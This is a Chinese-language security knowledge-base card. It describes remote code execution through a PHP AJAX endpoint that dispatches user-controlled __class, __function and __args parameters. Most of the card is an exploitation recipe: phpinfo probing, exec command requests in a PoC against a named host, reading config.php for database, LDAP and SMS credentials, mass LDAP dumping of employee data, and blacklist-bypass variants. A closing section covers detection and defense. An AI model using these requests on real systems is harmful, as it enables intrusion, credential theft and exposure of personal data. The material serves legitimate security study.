---
id: web-php-rce-ajax-class-function-args-dynamic-dispatch-any-function
title: PHP AJAX 调度端点用户可控 __class/__function/__args：去掉 __class 参数回落到任意全局函数，phpinfo 探测后用 exec+__args 执行命令
type: scenario
domain: web
path: web/php/rce
technique: php-ajax-dynamic-class-function-dispatch-arbitrary-call
tags:
- php
- rce
- dynamic-call
- ajax
- arbitrary-function-call
- config-credentials
- ldap
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1345
  verified_at: '2026-12-17T04:33:05+08:00'
  notes: 已对照原文全文与 8 张截图核对：01 GET /ajax?__class=news&__function=getLast 正常请求；02 __function=phpinfo 请求；03 phpinfo 返回 PHP Version 5.6.36；04 GET /ajax?__function=exec&__args=echo RCE；05 页面回显 RCE；06 __function=exec&__args=cat config.php 请求（图末尾多出 RCE 字样，原文为手改重放）；07 config.php 内容页已打码；08 LDAPSoft 显示 ou=people (1000+) uid 条目（值打码）。删 __class 回落全局函数、__args 实参、exec 执行、20 个数据库/LDAP/SMS API Key、仅只读 LDAP 约 4 万员工信息、phpMyAdmin 仅 localhost 可达等均与原文一致。原文无 CVE；PHP 5.6.36 仅为 phpinfo 测试环境版本，未设 affected_versions 正确。修正：正文'作者用页面中见过的参数名'改为'原文用…'（knowledge 与 staging 同步）。dedup 仅自身 duplicate，其余为 new，dup-scan 无涉及本卡片对；无 sources/URL/文章ID/比赛名。
url: /docs/web/php/rce/web-php-rce-ajax-class-function-args-dynamic-dispatch-any-function/
draft: false
kb_aliases:
- ajax __class __function
- 删 __class 调 phpinfo
- __function=exec __args
- PHP 动态调度任意函数调用
- AJAX 端点任意方法调用
---

## 一句话结论

站点的 `/ajax` 调度端点按请求参数 `__class`/`__function` 动态调用类方法（正常请求如 `GET /ajax?__class=news&__function=getLast`）；当 `__class` 为空/缺省时代码回落到直接按 `__function` 调全局函数，于是 `GET /ajax?__function=phpinfo` 先确认任意函数调用，再用 `__function=exec&__args=<cmd>`（参数名 `__args`）获得命令执行，最终读 `config.php` 拿到 20 个数据库凭据、企业内部 LDAP 凭据与短信服务 API Key，可读取约 4 万名员工的 LDAP 目录信息。

## 原理

- **入口与正常调用**：页面的新闻等模块通过 AJAX 请求 `/ajax?__class=news&__function=getLast` 获取 HTML。端点把 `__class` 当类名、`__function` 当方法/函数名做 PHP 动态调用（等价于 `$class::$function(...)` 或 `call_user_func`），`__args` 作为调用参数传入。
- **删掉 __class 的回落**：动态调用代码在 `__class` 为空时通常会退化成直接调用全局函数（`$function(...)`），否则报错。原文先尝试 `stdClass` 等类/方法均不可用，干脆删掉 `class` 参数试 `__function=phpinfo`——`GET /ajax?__function=phpinfo` 直接返回了 PHP 5.6.36 的 phpinfo 页面，证明此时任何不带 `__class` 的 PHP 全局函数都能被调用。
- **取参数名 __args**：要执行命令还需给函数传参。原文用页面中见过的参数名 `args`（即 `__args`）拼接：`GET /ajax?__function=exec&__args=echo RCE`，响应回显 `RCE`，确认 `__args` 会被当作函数的第一个实参；`exec()` 的返回值（最后一行输出）被端点回显，所以结果直接可见。
- **为什么能 RCE**：`exec`（以及 `system`、`shell_exec`、`passthru` 等内置函数）未被 `disable_functions` 禁用，而端点没有任何函数名白名单，直接把用户传入的 `__function` 当回调调用——「用户可控的参数名/方法名交给动态调用」就是 sink。
- **二次利用**：`exec` 可读写服务器文件（如 `cat config.php`），原文在配置文件中发现约 20 个数据库的登录/密码、一个 LDAP 服务器凭据和一个短信发送服务的 API Key；随后用 LDAP 客户端（原文用 LDAPSoft）以只读权限连接 LDAP，导出约 40,000 名员工记录（姓名、个人邮箱、生日、电话、明文随机口令、The MiFare RFID 标签信息、Windows 会话个人目录），并可凭 SMS API Key 向全公司群发短信。

## 触发条件

- 应用存在把请求参数（如 `__class`/`__function`/`__args`）传给 PHP 动态类/函数调用的端点，且无类名/函数名白名单；
- `__class` 缺省/为空时端点回落到调用全局函数；
- `__args` 一类参数被原样作为实参传入；
- 目标 `disable_functions` 未禁 `exec`/`system`/`shell_exec` 等函数，且 PHP 版本也符合（原文为 PHP 5.6.36）；
- 服务端配置文件可读（Web 目录/应用目录），配置中含数据库、LDAP、短信等凭据。

## 利用步骤

1. 抓取正常 AJAX 请求：`GET /ajax?__class=news&__function=getLast`，确认 `__class`/`__function` 两个参数被用作动态调用。
2. 删除 `__class` 参数，发送 `GET /ajax?__function=phpinfo`，若返回 phpinfo 页面（原文显示 PHP Version 5.6.36）即证明任意全局函数调用成立。
3. 试探实参参数名：`GET /ajax?__function=exec&__args=echo RCE`，响应出现 `RCE` 即确认 `__args` 生效。
4. 读文件/枚举：`GET /ajax?__function=exec&__args=cat config.php`（或用 ls 定位），在响应中获取数据库登录/口令、LDAP 服务器凭据、SMS 服务 API Key。
5. LDAP 横向：用 LDAP 客户端连接配置中的 LDAP 服务器（只读权限即可），按 `ou=people` 枚举约 40,000 名员工条目（含姓名/邮箱/生日/电话/明文口令/RFID 标签/Windows 会话目录）。
6. 其他影响：用 SMS API Key 发 HTTP 请求向全公司群发短信；用数据库凭据访问本机 phpMyAdmin（仅 localhost 可达）。

## PoC

```http
GET /ajax?__function=phpinfo HTTP/1.1
Host: target.fr

GET /ajax?__function=exec&__args=echo RCE HTTP/1.1
Host: target.fr

GET /ajax?__function=exec&__args=cat config.php HTTP/1.1
Host: target.fr
```

```text
GET /ajax?__class=news&__function=getLast   ← 正常业务请求（两个参数）
GET /ajax?__function=phpinfo                → phpinfo 页面（任意函数调用）
GET /ajax?__function=exec&__args=echo RCE   → 响应 RCE（确认 __args 为实参）
GET /ajax?__function=exec&__args=cat config.php → config.php 内容（数据库/LDAP/SMS 凭据）
```

## 变体与关联

- 关联：PHP 可变函数/可变类调用类 sink，如 `web-php-rce-variable-class-function-call-reflection`（`new $v1($v2())`）、`web-php-rce-call-user-func-leading-backslash-blacklist-bypass`（call_user_func + 黑名单绕过）、`web-php-rce-class-exists-new-classname-builtin-instantiation`（class_exists+new 任意内置类）。
- 变体：若端点对 `__function` 做了黑名单，可尝试 `\system` 前导反斜杠、大小写、函数名拼接或改用其他等价函数（`system`/`passthru`/`shell_exec`/`popen`）；若 `__class` 不可省，则寻找允许的方法（`__call`/魔术方法）或类名大小写/命名空间差异。
- 影响链：RCE → 读配置文件凭据 → LDAP 目录信息泄露（员工 PII/RFID/口令）→ 物理门禁与短信通道滥用；同类配置文件凭据也常见于数据库、Redis、第三方 API Key。

## 检测与防御

- 检测：`/ajax` 等调度端点上 `__function`/`__class` 参数值出现 `phpinfo`、`exec`、`system`、`passthru`、`shell_exec`、`file_get_contents` 等敏感函数名；同一 IP 高频更换 `__function`/`__args`；`disable_functions` 未启用时的命令执行告警。
- 防御：为 `__class`/`__function` 建白名单（只允许业务类与方法），禁止 `__class` 为空回落全局函数；禁止把请求参数直接拼进 `call_user_func`/`$f()`/反射调用；`disable_functions` 禁用命令执行与文件读取函数；对配置文件的数据库/LDAP/短信 API 凭据最小权限化并加密、轮换；LDAP 服务只对必要网段开放并限制返回属性（不应包含明文口令与 RFID 标识）；数据库/phpMyAdmin 不得对公网暴露。
